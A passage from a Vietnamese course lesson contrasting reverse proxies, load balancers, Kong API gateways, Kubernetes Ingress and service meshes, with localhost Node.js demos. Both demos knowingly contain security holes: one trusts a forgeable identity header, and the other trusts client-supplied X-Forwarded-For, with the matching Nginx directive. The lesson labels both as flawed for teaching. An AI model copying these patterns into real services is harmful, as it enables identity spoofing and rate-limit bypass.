<p>Đúng tại ngưỡng bốn nhu cầu này, <strong>API Gateway</strong> như Kong phát huy giá trị — và lý do Kong quen mắt với người học Nginx là vì <strong>chính Kong Gateway chạy trên nền OpenResty/Nginx</strong>, bọc thêm mô hình quản lý khai báo (Service, Route, Upstream, Consumer) cùng kho plugin cắm là chạy để bạn không phải tự viết Lua thủ công. Sang <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-1-kong-vs-nginx">Bài 7.1</a>, ta sẽ đặt cùng một yêu cầu lên bàn cân giữa Nginx thuần và Kong.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nghĩ rằng "Nginx chỉ là reverse proxy nên không cân bằng tải được, còn Kong là thứ hoàn toàn tách rời khỏi Nginx."</strong> Sự thật là Nginx thuần đã làm được cả reverse proxy lẫn cân bằng tải L7 (nhờ khối <code>upstream</code>), còn Kong thì chạy <em>ngay trên nền</em> OpenResty/Nginx. Khác biệt giữa chúng không nằm ở tốc độ chuyển tiếp gói HTTP mà nằm ở việc có sẵn tầng quản trị API (consumer, khoá/JWT, hạn mức theo gói, chuỗi plugin) hay phải tự lắp ráp.</p></div>

<h3>Ingress của Kubernetes (và Gateway API): cánh cửa vào cụm container</h3>
<p>Khi hệ thống lớn hơn một VPS chạy Docker Compose và chuyển lên <strong>Kubernetes (K8s — trình điều phối container)</strong> để chạy hàng chục bản sao container (gọi là <strong>Pod</strong>) trên nhiều máy chủ, bạn gặp ngay một bài toán mới. IP của Pod chỉ là IP tạm: Pod chết rồi Kubernetes bật Pod mới là đổi sang IP khác. Bên trong cụm, đối tượng <strong>Service</strong> của Kubernetes giải bài toán đó bằng cách cấp một địa chỉ ảo ổn định và cân bằng tải L4 tới các Pod khoẻ mạnh. Nhưng Service mặc định chỉ sống bên trong cụm — vậy request HTTP/HTTPS từ Internet chui vào bằng đường nào?</p>
<p>Đó là chỗ xuất hiện <strong>Kubernetes Ingress</strong> (cổng vào tầng HTTP/HTTPS của cụm): một tệp cấu hình YAML khai báo luật chia đường theo tên miền (Host), đường dẫn (Path) và chứng chỉ TLS để dẫn khách từ ngoài vào đúng Service bên trong. Một điểm khiến gần như mọi người mới đều vấp: <strong>tự thân tệp YAML <code>Ingress</code> không chạy được gì cả</strong>. Bạn bắt buộc phải cài một <strong>Ingress Controller (bộ điều khiển Ingress)</strong> — tức là một phần mềm proxy thật chạy trong cụm (ví dụ <strong>Kong Ingress Controller</strong> hoặc NGINX Ingress Controller của F5) liên tục đọc các tệp <code>Ingress</code> rồi tự cấu hình đường đi thật.</p>

<div class="callout warn"><p><strong>Cảnh báo quan trọng năm 2026 về NGINX Ingress Controller:</strong> đừng nhầm hai dự án khác nhau có tên na ná nhau. Dự án cộng đồng <code>kubernetes/ingress-nginx</code> đã <strong>ngừng bảo trì từ 03/2026</strong>, vì vậy cụm mới không nên chọn nó nữa (ưu tiên chuyển sang <strong>Kubernetes Gateway API</strong> hoặc controller khác còn được bảo trì). Trong khi đó, <strong>NGINX Ingress Controller của F5</strong> (<code>nginxinc/kubernetes-ingress</code>) là một mã nguồn tách biệt và do F5 duy trì độc lập.</p></div>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Cloud L4 Load Balancer</span><span class="lz-d">Cấp một địa chỉ IP công khai cho cả cụm và chuyển lưu lượng TCP cổng 80/443 vào các máy nút (node).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Ingress Controller</span><span class="lz-d">Đọc luật <code>Ingress</code> hoặc <code>Gateway API</code> (vd: Kong Ingress Controller hoặc F5 NGINX Ingress Controller), kết thúc TLS và khớp Host/Path.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Kubernetes Service</span><span class="lz-d">Đầu mối nội bộ ổn định (<code>rooms-svc</code>, <code>bookings-svc</code>) luôn biết IP mới nhất của các Pod đang sống.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Các Pod ứng dụng</span><span class="lz-d">Từng bản sao Node.js hay Spring Boot (<code>rooms-1</code>, <code>rooms-2</code>) chạy logic nghiệp vụ.</span></div>
</div>

<p>Dưới đây là dáng một tệp <code>Ingress</code> chuẩn của Kubernetes <em>(chỉ minh hoạ cú pháp — không chạy trên máy soạn vì không có cụm Kubernetes)</em>:</p>

<pre><code class="language-yaml"><span class="tok-comment"># ingress.yaml — Kubernetes Ingress chuẩn (chỉ có định tuyến host/path/TLS cơ bản)</span>
<span class="tok-comment"># (chỉ minh hoạ — không chạy trên máy soạn; cần cụm Kubernetes)</span>
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: labflow-ingress
  annotations:
    <span class="tok-comment"># Luật nâng cao như rate limit KHÔNG có trong chuẩn Ingress;</span>
    <span class="tok-comment"># mỗi nhà cung cấp phải tự chế annotation riêng!</span>
    konghq.com/strip-path: "true"
spec:
  ingressClassName: kong
  rules:
    - host: api.labflow.local
      http:
        paths:
          - path: /api/rooms
            pathType: Prefix
            backend:
              service:
                name: rooms-svc
                port:
                  number: 3001
          - path: /api/bookings
            pathType: Prefix
            backend:
              service:
                name: bookings-svc
                port:
                  number: 8080</code></pre>

<p>Để ý dòng chú thích ở mục <code>annotations:</code> — đó chính là giới hạn của Ingress đời cũ. Đặc tả <code>Ingress</code> chỉ chuẩn hoá các luật cơ bản (host, path, TLS). Hễ đội muốn khớp theo header, chia tỷ lệ canary hay chặn lượt gọi, mỗi Ingress Controller lại tự đặt hàng chục dòng <code>annotations</code> khác nhau không mang sang công cụ khác được. Vì thế Kubernetes ra mắt <strong>Gateway API</strong> (tách rõ tài nguyên <code>GatewayClass</code>, <code>Gateway</code> và <code>HTTPRoute</code> theo vai trò vận hành vs lập trình viên, hỗ trợ sẵn khớp header và chia trọng số). Tuy vậy, quản lý API đầy đủ (danh sách đối tác, vòng đời API key, hạn mức gói) vẫn thuộc tầng <strong>API Gateway</strong> — trên Kubernetes, nhiều đội chọn chạy chính Kong làm Ingress/Gateway API Controller để khỏi chồng hai lớp cổng ngoài. Phần cấu hình cụm thật bạn sẽ học kỹ ở <a href="/courses/kubernetes/learn?lessonSlug=k8s-3-3-ingress">Kubernetes 3.3 (Ingress và TLS)</a> và <a href="/courses/kubernetes/learn?lessonSlug=k8s-3-4-gateway">Kubernetes 3.4 (Gateway API)</a>.</p>

<h3>Istio và Linkerd ở tầng trong: Service Mesh thật sự làm gì</h3>
<p>Giờ đi qua khỏi cửa chính vào sâu bên trong một hệ thống lớn có 25 microservice viết bằng cả Node.js, Spring Boot, Python và Go. Khi <code>bookings-service</code> gọi sang <code>rooms-service</code> ở tầng trong (<strong>East–West traffic — lưu lượng Đông–Tây</strong>), năm cơn đau mới bắt đầu hiện ra:</p>
<ul>
  <li><strong>Mã hoá và xác thực bên trong mạng nội bộ:</strong> Làm sao <code>rooms-service</code> chắc chắn bên đang gọi đúng là <code>bookings-service</code> chứ không phải một Pod bị chiếm quyền đang dò quét mạng nội bộ?</li>
  <li><strong>Xoay vòng chứng chỉ TLS ngắn hạn:</strong> Tự cài và xoay chứng chỉ mTLS (xác thực hai chiều bằng chứng chỉ) bằng tay cho 25 service viết bằng 4 ngôn ngữ rất dễ sót và gây sập khi chứng chỉ hết hạn.</li>
  <li><strong>Thử lại (retry) và timeout đồng nhất:</strong> Nếu code Node.js tự retry quá gắt còn code Java quên đặt timeout, một service hơi chậm có thể kéo sập dây chuyền cả hệ thống.</li>
  <li><strong>Đo đạc đồng bộ mọi chặng nội bộ:</strong> Muốn biết độ trễ, tỉ lệ lỗi và đường vết giữa mọi cặp service mà không phải bắt cả 4 đội cùng nâng cấp thư viện SDK.</li>
</ul>
<p><strong>Service Mesh (lưới dịch vụ)</strong> — nổi tiếng nhất là <strong>Istio</strong> và <strong>Linkerd</strong> — giải quyết chuyện này bằng cách rút hết phần việc mạng ra khỏi mã ứng dụng và giao cho tầng proxy dữ liệu chuyên trách. Theo mô hình truyền thống, lưới gắn một <strong>sidecar proxy (proxy chạy kèm)</strong> siêu nhẹ (Envoy trong Istio, <code>linkerd2-proxy</code> trong Linkerd) đứng sát vách từng Pod: code Node.js hay Spring Boot vẫn gọi HTTP nội bộ bình thường, còn cặp sidecar âm thầm bọc kết nối bằng mTLS, gắn danh tính mật mã (như chuẩn SPIFFE ID), tự thử lại khi gặp lỗi <code>503</code> thoáng qua và xuất chỉ số quan sát. Tuy nhiên, service mesh <strong>không phải lúc nào cũng dùng sidecar</strong>: Istio còn có <strong>chế độ ambient</strong> không dùng sidecar (ổn định từ bản <strong>1.24</strong>), tách mặt phẳng dữ liệu thành proxy tầng L4 chạy theo từng node (<strong><code>ztunnel</code></strong> lo mTLS và danh tính) cộng thêm các <strong><code>waypoint</code> proxy</strong> tầng L7 chỉ bật ở nơi cần luật HTTP hoặc retry.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Control Plane — Mặt phẳng điều khiển (Istiod / Linkerd control plane)</div><div class="lz-nsub">KHÔNG trực tiếp chở gói tin người dùng. Đóng vai bộ não cấp chứng chỉ mTLS ngắn hạn và đẩy luật phân quyền/retry xuống tất cả các sidecar.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Outbound Sidecar cạnh bookings-service (Data Plane — Mặt phẳng dữ liệu)</div><div class="lz-nsub">Chặn cuộc gọi đi ra từ <code>bookings</code>, bọc mTLS kèm danh tính của <code>bookings</code>, áp timeout và tự thử lại khi gặp <code>503</code> thoáng qua.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Inbound Sidecar cạnh rooms-service (Data Plane — Mặt phẳng dữ liệu)</div><div class="lz-nsub">Soi chứng chỉ mTLS của bên gọi theo luật cho phép (Pod lạ gọi thẳng bị chặn <code>403</code>), ghi chỉ số, rồi mới giao request sạch cho <code>rooms-service</code>.</div></div></div>
</div>

<p><strong>Vì sao Service Mesh KHÔNG thay được API Gateway — và khi nào nên tránh xa nó:</strong> Istio và Linkerd rất mạnh ở giao tiếp Đông–Tây giữa các service trong nhà, nhưng chúng không sinh ra để quản lý đối tượng consumer bên ngoài, cấp/thu hồi API key theo đối tác, gói hạn mức Free–Pro hay gộp dữ liệu BFF. Ở các tập đoàn lớn, <strong>API Gateway đứng giữ cửa Bắc–Nam bên ngoài rồi bàn giao request vào Service Mesh bên trong</strong>. Quan trọng không kém: <strong>ĐỪNG bao giờ cài Istio hay Linkerd cho đồ án sinh viên hay một VPS nhỏ có 2–5 service.</strong> Cứ mỗi Pod lại mọc thêm một container proxy ăn CPU và RAM, lỗi chứng chỉ/chính sách cực kỳ khó gỡ, và cả đội sẽ mất hàng tuần vật lộn với YAML thay vì làm tính năng. Góc nhìn kiến trúc sâu hơn về service mesh bạn sẽ học kỹ ở <a href="/courses/software-architecture/learn?lessonSlug=swarch-10-2-gateway-bff">Kiến trúc Phần mềm 10.2</a> và các mẫu chống sập dây chuyền ở <a href="/courses/distributed-systems">Hệ thống Phân tán</a>.</p>

<h3>Chạy thử từng bước: nhìn cả bốn tầng chạy thật — và so proxy thuần với API Gateway</h3>
<p>Lý thuyết chỉ thật sự dính vào đầu khi bạn nhìn gói HTTP chạy qua từng tầng trên <code>127.0.0.1</code>. Ta giữ ranh giới hai lớp thật rõ: trước hết là <strong>hai script Node.js 22+ chạy thật</strong> cho ra output đã kiểm chứng; sau đó là <strong>bản cấu hình Kong OSS <code>kong:3.9</code> tương đương</strong> (chưa chạy trên máy soạn — để bạn tự chạy bằng Docker trên máy mình).</p>

<p><strong>Demo 1 — Cả bốn vai trò cùng chạy trên một bản đồ request thật:</strong> tệp <code>chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code> bật cùng lúc một Reverse Proxy ở biên (<code>21420</code>), một API Gateway (<code>21422</code>), một Load Balancer (<code>21423</code>) đứng trước hai bản sao giống hệt nhau của <code>rooms-service</code> (<code>rooms-1</code> ở <code>21424</code>, <code>rooms-2</code> ở <code>21425</code>), và một cặp sidecar Service Mesh mô phỏng (<code>21427</code> ↔ <code>21428</code>) cho cuộc gọi Đông–Tây từ <code>bookings-service</code> (<code>21426</code>) sang <code>rooms-service</code>. Lưu tệp rồi chạy:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</span>
<span class="tok-comment">// Chay voi Node 22+: node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</span>
import http from 'node:http';

const PORT_EDGE_PROXY = 21420;
const PORT_WEB = 21421;
const PORT_GATEWAY = 21422;
const PORT_ROOMS_LB = 21423;
const PORT_ROOMS_1 = 21424;
const PORT_ROOMS_2 = 21425;
const PORT_BOOKINGS = 21426;
const PORT_BOOKINGS_SIDECAR_OUT = 21427;
const PORT_ROOMS_SIDECAR_IN = 21428;

const API_KEYS = new Map([
  ['key-mobile-01', { consumer: 'labflow-mobile' }],
]);
const ALLOWED_MESH_CALLERS = new Set([
  'spiffe://labflow.internal/ns/prod/sa/bookings',
]);

let lbCalls = 0;
let lbCursor = 0;
let meshTransientFaultLeft = 1;

<span class="tok-comment">// 1. Web frontend (ứng dụng web/SSR, không phải API)</span>
const webApp = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    layer: 'web-frontend',
    path: req.url,
    forwardedProto: req.headers['x-forwarded-proto'],
  }));
});

<span class="tok-comment">// 2. Hai bản sao giống hệt nhau của rooms-service (rooms-1 và rooms-2)</span>
const makeRoomsReplica = (replicaName) =&gt;
  http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: 'rooms-service',
      replica: replicaName,
      path: req.url,
      consumer: req.headers['x-consumer-id'] ?? 'internal-mesh',
      meshCaller: req.headers['x-mesh-spiffe'] ?? null,
      available: true,
    }));
  });

const rooms1 = makeRoomsReplica('rooms-1');
const rooms2 = makeRoomsReplica('rooms-2');

<span class="tok-comment">// 3. Load Balancer chỉ chia tải giữa các bản sao giống nhau của rooms-service</span>
const roomsReplicas = [
  &#96;http://127.0.0.1:&#36;{PORT_ROOMS_1}&#96;,
  &#96;http://127.0.0.1:&#36;{PORT_ROOMS_2}&#96;,
];
const roomsLB = http.createServer(async (req, res) =&gt; {
  lbCalls++;
  for (let attempt = 0; attempt &lt; roomsReplicas.length; attempt++) {
    const idx = lbCursor % roomsReplicas.length;
    lbCursor++;
    const target = roomsReplicas[idx];
    try {
      const upstream = await fetch(&#96;&#36;{target}&#36;{req.url}&#96;, {
        headers: {
          'x-consumer-id': String(req.headers['x-consumer-id'] ?? ''),
        },
      });
      res.writeHead(upstream.status, {
        'Content-Type': 'application/json',
        'X-LB-Target': target,
      });
      res.end(await upstream.text());
      return;
    } catch {
      <span class="tok-comment">// Bản sao này đã chết -&gt; LB tự động chuyển sang bản sao tiếp theo</span>
    }
  }
  res.writeHead(503, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ error: 'All rooms replicas down' }));
});

<span class="tok-comment">// 4. Mô phỏng Service Mesh (Đông-Tây): KHÔNG có mTLS thật — chỉ dùng header x-mesh-spiffe</span>
<span class="tok-comment">//    để minh hoạ luồng retry + luật phân quyền (mesh thật lấy danh tính từ chứng chỉ TLS)</span>
const roomsInboundSidecar = http.createServer(async (req, res) =&gt; {
  const caller = req.headers['x-mesh-spiffe'];
  if (typeof caller !== 'string' || !ALLOWED_MESH_CALLERS.has(caller)) {
    res.writeHead(403, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Mesh authz policy denied (simulated SPIFFE header): untrusted internal caller' }));
    return;
  }
  if (meshTransientFaultLeft &gt; 0) {
    meshTransientFaultLeft--;
    res.writeHead(503, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Transient pod restart 503' }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_1}&#36;{req.url}&#96;, {
    headers: { 'x-mesh-spiffe': caller },
  });
  res.writeHead(upstream.status, { 'Content-Type': 'application/json' });
  res.end(await upstream.text());
});

const bookingsOutboundSidecar = http.createServer(async (req, res) =&gt; {
  const spiffe = 'spiffe://labflow.internal/ns/prod/sa/bookings';
  let attempts = 0;
  let lastRes;
  while (attempts &lt; 2) {
    attempts++;
    lastRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_SIDECAR_IN}&#36;{req.url}&#96;, {
      headers: { 'x-mesh-spiffe': spiffe },
    });
    if (lastRes.status !== 503) break;
  }
  res.writeHead(lastRes.status, {
    'Content-Type': 'application/json',
    'X-Mesh-Retries': String(attempts - 1),
  });
  res.end(await lastRes.text());
});

<span class="tok-comment">// 5. bookings-service (chỉ gọi sidecar cục bộ, không tự viết code retry hay mTLS)</span>
const bookingsService = http.createServer(async (req, res) =&gt; {
  const check = await fetch(&#96;http://127.0.0.1:&#36;{PORT_BOOKINGS_SIDECAR_OUT}/check?room=Lab-A101&#96;);
  const checkBody = await check.json();
  res.writeHead(201, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    service: 'bookings-service',
    bookedBy: req.headers['x-consumer-id'],
    eastWestCheck: {
      status: check.status,
      meshRetries: Number(check.headers.get('x-mesh-retries') ?? 0),
      simulatedCaller: checkBody.meshCaller,
      answeredByReplica: checkBody.replica,
    },
  }));
});

<span class="tok-comment">// 6. API Gateway (Bắc-Nam): kiểm API key, cắt tiền tố /api, chia đường sang nhiều service</span>
let reqSeq = 0;
const apiGateway = http.createServer(async (req, res) =&gt; {
  const reqId = &#96;gw-&#36;{String(++reqSeq).padStart(2, '0')}&#96;;
  const key = req.headers['x-api-key'];
  const auth = typeof key === 'string' ? API_KEYS.get(key) : null;
  if (!auth) {
    res.writeHead(401, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Unauthorized at API Gateway' }));
    return;
  }
  const urlPath = req.url ?? '/';
  let targetUrl = null;
  if (urlPath.startsWith('/api/rooms')) {
    const rest = urlPath.slice('/api/rooms'.length) || '/';
    targetUrl = &#96;http://127.0.0.1:&#36;{PORT_ROOMS_LB}&#36;{rest}&#96;;
  } else if (urlPath.startsWith('/api/bookings')) {
    const rest = urlPath.slice('/api/bookings'.length) || '/';
    targetUrl = &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#36;{rest}&#96;;
  }
  if (!targetUrl) {
    res.writeHead(404, { 'Content-Type': 'application/json', 'X-Request-Id': reqId });
    res.end(JSON.stringify({ error: 'Unknown API route' }));
    return;
  }
  const upstream = await fetch(targetUrl, {
    method: req.method,
    headers: { 'x-consumer-id': auth.consumer, 'x-request-id': reqId },
  });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Request-Id': reqId,
    'X-Handled-By': 'api-gateway',
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// 7. Edge Reverse Proxy (giống Nginx ở biên): chỉ tách /web vs /api, gắn X-Forwarded-*</span>
const edgeProxy = http.createServer(async (req, res) =&gt; {
  const urlPath = req.url ?? '/';
  const isApi = urlPath.startsWith('/api/');
  const target = isApi
    ? &#96;http://127.0.0.1:&#36;{PORT_GATEWAY}&#36;{urlPath}&#96;
    : &#96;http://127.0.0.1:&#36;{PORT_WEB}&#36;{urlPath}&#96;;
  const headers = {
    'x-forwarded-proto': 'https',
    'x-forwarded-for': '203.0.113.42',
  };
  if (req.headers['x-api-key']) headers['x-api-key'] = String(req.headers['x-api-key']);
  const upstream = await fetch(target, { method: req.method, headers });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Edge-Proxy': 'nginx-sim',
  });
  res.end(await upstream.text());
});

const listen = (s, p) =&gt; new Promise((ok) =&gt; s.listen(p, '127.0.0.1', ok));
const close = (s) =&gt; new Promise((ok) =&gt; (s.listening ? s.close(ok) : ok()));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

const allServers = [
  webApp, rooms1, rooms2, roomsLB,
  roomsInboundSidecar, bookingsOutboundSidecar, bookingsService,
  apiGateway, edgeProxy,
];

try {
  await Promise.all([
    listen(webApp, PORT_WEB),
    listen(rooms1, PORT_ROOMS_1),
    listen(rooms2, PORT_ROOMS_2),
    listen(roomsLB, PORT_ROOMS_LB),
    listen(roomsInboundSidecar, PORT_ROOMS_SIDECAR_IN),
    listen(bookingsOutboundSidecar, PORT_BOOKINGS_SIDECAR_OUT),
    listen(bookingsService, PORT_BOOKINGS),
    listen(apiGateway, PORT_GATEWAY),
    listen(edgeProxy, PORT_EDGE_PROXY),
  ]);

  const r1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/web/home&#96;);
  console.log(&#96;1. [Reverse Proxy] GET /web/home =&gt; HTTP &#36;{r1.status} &#36;{await r1.text()}&#96;);

  const r2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  const r3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;2. [GW + LB #1]    GET /api/rooms/list =&gt; HTTP &#36;{r2.status} &#36;{await r2.text()}&#96;);
  console.log(&#96;3. [GW + LB #2]    GET /api/rooms/list =&gt; HTTP &#36;{r3.status} &#36;{await r3.text()}&#96;);

  const lbBefore = lbCalls;
  const r4 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;);
  console.log(&#96;4. [GW Block]      Khong key =&gt; HTTP &#36;{r4.status} &#36;{await r4.text()} (lbCalls: &#36;{lbBefore} -&gt; &#36;{lbCalls})&#96;);

  await close(rooms2);
  const r5 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  const r6 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/rooms/list&#96;, {
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;5. [LB Failover 1] rooms-2 da tat =&gt; HTTP &#36;{r5.status} &#36;{await r5.text()}&#96;);
  console.log(&#96;6. [LB Failover 2] rooms-2 da tat =&gt; HTTP &#36;{r6.status} &#36;{await r6.text()}&#96;);

  const r7 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_EDGE_PROXY}/api/bookings/create&#96;, {
    method: 'POST',
    headers: { 'x-api-key': 'key-mobile-01' },
  });
  console.log(&#96;7. [Service Mesh]  POST /api/bookings/create =&gt; HTTP &#36;{r7.status} &#36;{await r7.text()}&#96;);

  const r8 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ROOMS_SIDECAR_IN}/check?room=Lab-A101&#96;, {
    headers: { 'x-mesh-spiffe': 'spiffe://labflow.internal/ns/dev/sa/unknown-pod' },
  });
  console.log(&#96;8. [Mesh Authz Sim] Pod khong hop le goi rooms-sidecar =&gt; HTTP &#36;{r8.status} &#36;{await r8.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all(allServers.map(close));
}</code></pre>

<pre><code class="language-bash">node chay/api-gateway-0-1-so-sanh/01-four-layers-in-action.mjs</code></pre>
<div class="out">1. [Reverse Proxy] GET /web/home =&gt; HTTP 200 {"layer":"web-frontend","path":"/web/home","forwardedProto":"https"}
2. [GW + LB #1]    GET /api/rooms/list =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
3. [GW + LB #2]    GET /api/rooms/list =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-2","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
4. [GW Block]      Khong key =&gt; HTTP 401 {"error":"Unauthorized at API Gateway"} (lbCalls: 2 -&gt; 2)
5. [LB Failover 1] rooms-2 da tat =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
6. [LB Failover 2] rooms-2 da tat =&gt; HTTP 200 {"service":"rooms-service","replica":"rooms-1","path":"/list","consumer":"labflow-mobile","meshCaller":null,"available":true}
7. [Service Mesh]  POST /api/bookings/create =&gt; HTTP 201 {"service":"bookings-service","bookedBy":"labflow-mobile","eastWestCheck":{"status":200,"meshRetries":1,"simulatedCaller":"spiffe://labflow.internal/ns/prod/sa/bookings","answeredByReplica":"rooms-1"}}
8. [Mesh Authz Sim] Pod khong hop le goi rooms-sidecar =&gt; HTTP 403 {"error":"Mesh authz policy denied (simulated SPIFFE header): untrusted internal caller"}</div>

<p><em>(Kết quả một lần chạy thật đo trên máy soạn: macOS arm64, Node v22.23.3 — máy bạn sẽ cho cùng luồng logic này.)</em> Đọc từng dòng output, bạn thấy rõ ngay ranh giới cả bốn tầng:</p>
<ul>
  <li><strong>Dòng 1 (Reverse Proxy):</strong> <code>/web/home</code> đi thẳng vào <code>web-frontend</code> kèm <code>forwardedProto: "https"</code>, không hề đi qua kiểm tra API.</li>
  <li><strong>Dòng 2–3 (API Gateway + Load Balancer):</strong> Gateway kiểm <code>key-mobile-01</code> ra danh tính <code>labflow-mobile</code> và cắt tiền tố <code>/api/rooms</code> thành <code>/list</code>; sau đó Load Balancer luân phiên đẩy sang hai bản sao <code>rooms-1</code> và <code>rooms-2</code>.</li>
  <li><strong>Dòng 4 (Gateway chặn sớm ở cửa):</strong> Thiếu khoá nhận <code>401</code> ngay tại API Gateway — nhìn <code>lbCalls: 2 -&gt; 2</code> là thấy Load Balancer và backend phía sau không mất một nhịp CPU nào.</li>
  <li><strong>Dòng 5–6 (Load Balancer tự chuyển dự phòng):</strong> Sau khi tắt hẳn <code>rooms-2</code>, Load Balancer tự lái cả hai request về <code>rooms-1</code> đang sống, khách bên ngoài vẫn nhận <code>200</code> mượt mà.</li>
  <li><strong>Dòng 7–8 (Mô phỏng Service Mesh Đông–Tây):</strong> Khi <code>bookings-service</code> gọi nội bộ sang <code>rooms-service</code>, outbound sidecar tự thử lại khi gặp lỗi <code>503</code> thoáng qua (<code>meshRetries: 1</code>) nên đơn đặt phòng vẫn trả <code>201</code>; còn dòng 8 mô phỏng một Pod lạ gọi vào inbound sidecar và bị chặn <code>403</code>.</li>
</ul>

<div class="callout warn"><p><strong>Nói thẳng về dòng 7–8 — bản demo này KHÔNG có mTLS thật:</strong> trong đoạn Node.js trên, <code>x-mesh-spiffe</code> chỉ là một HTTP header thường ai cũng gõ giả được (chính dòng 8 tự đặt header đó bằng tay!). Nó chỉ đóng vai trò giữ chỗ để minh hoạ luồng retry và kiểm tra quyền mà chưa cần sinh chứng chỉ X.509. Trong một <strong>Service Mesh thật</strong> (Istio / Linkerd), bảo mật dựa trên đúng hai bước tách biệt: (1) proxy lấy danh tính SPIFFE từ <strong>chứng chỉ mật mã trong bắt tay mTLS</strong> do CA của mesh cấp — tuyệt đối không tin header HTTP do client gửi; và (2) bản thân mTLS mới chỉ xác thực <em>ai đang gọi</em>, còn để chặn Pod lạ bằng <strong><code>403 Forbidden</code></strong> bạn phải khai thêm <strong>luật phân quyền</strong> rõ ràng (như <code>AuthorizationPolicy</code> của Istio) chỉ cho phép <code>bookings</code> gọi <code>rooms</code>.</p></div>

<p><strong>Demo 2 — Hạn chế của chặn theo IP sau NAT chung và proxy cấu hình sai tin <code>X-Forwarded-For</code> so với API Gateway:</strong> tưởng tượng tình huống cực quen ở khuôn viên trường hay văn phòng công ty: cả khách miễn phí <code>partner-free</code> lẫn khách trả phí <code>partner-pro</code> cùng đi ra Internet qua chung một địa chỉ IP NAT <code>203.0.113.10</code>. Chạy <code>chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</code> để thấy hai vấn đề tách biệt: (1) vì sao giới hạn phẳng theo IP làm vạ lây khách trả phí dùng chung IP NAT, và (2) chuyện gì xảy ra khi một proxy bị <strong>cấu hình sai</strong> để tin header <code>X-Forwarded-For</code> của mọi client (tương đương đặt <code>set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For;</code> trong Nginx):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</span>
<span class="tok-comment">// Chay voi Node 22+: node chay/api-gateway-0-1-so-sanh/02-nginx-limit-vs-gateway.mjs</span>
import http from 'node:http';

const PORT_PLAIN_PROXY = 21430;
const PORT_API_GATEWAY = 21431;
const PORT_CATALOG = 21432;

const CONSUMERS = new Map([
  ['key-free-01', { consumer: 'partner-free', limit: 2 }],
  ['key-pro-99', { consumer: 'partner-pro', limit: 5 }],
]);

const catalogService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ ok: true, items: ['Oscilloscope', 'ESP32-Kit'] }));
});

<span class="tok-comment">// 1. Proxy cấu hình SAI: chỉ đếm theo IP và tin ngay X-Forwarded-For từ mọi client</span>
<span class="tok-comment">//    (tương đương đặt set_real_ip_from 0.0.0.0/0; real_ip_header X-Forwarded-For; — nginx.conf mặc định dùng $binary_remote_addr KHÔNG bị giả)</span>
const ipCounters = new Map();
const plainProxy = http.createServer(async (req, res) =&gt; {
  const clientIp = String(req.headers['x-forwarded-for'] ?? req.socket.remoteAddress).split(',')[0].trim();
  const count = (ipCounters.get(clientIp) ?? 0) + 1;
  ipCounters.set(clientIp, count);

  if (count &gt; 2) {
    res.writeHead(429, { 'Content-Type': 'application/json', 'Retry-After': '60' });
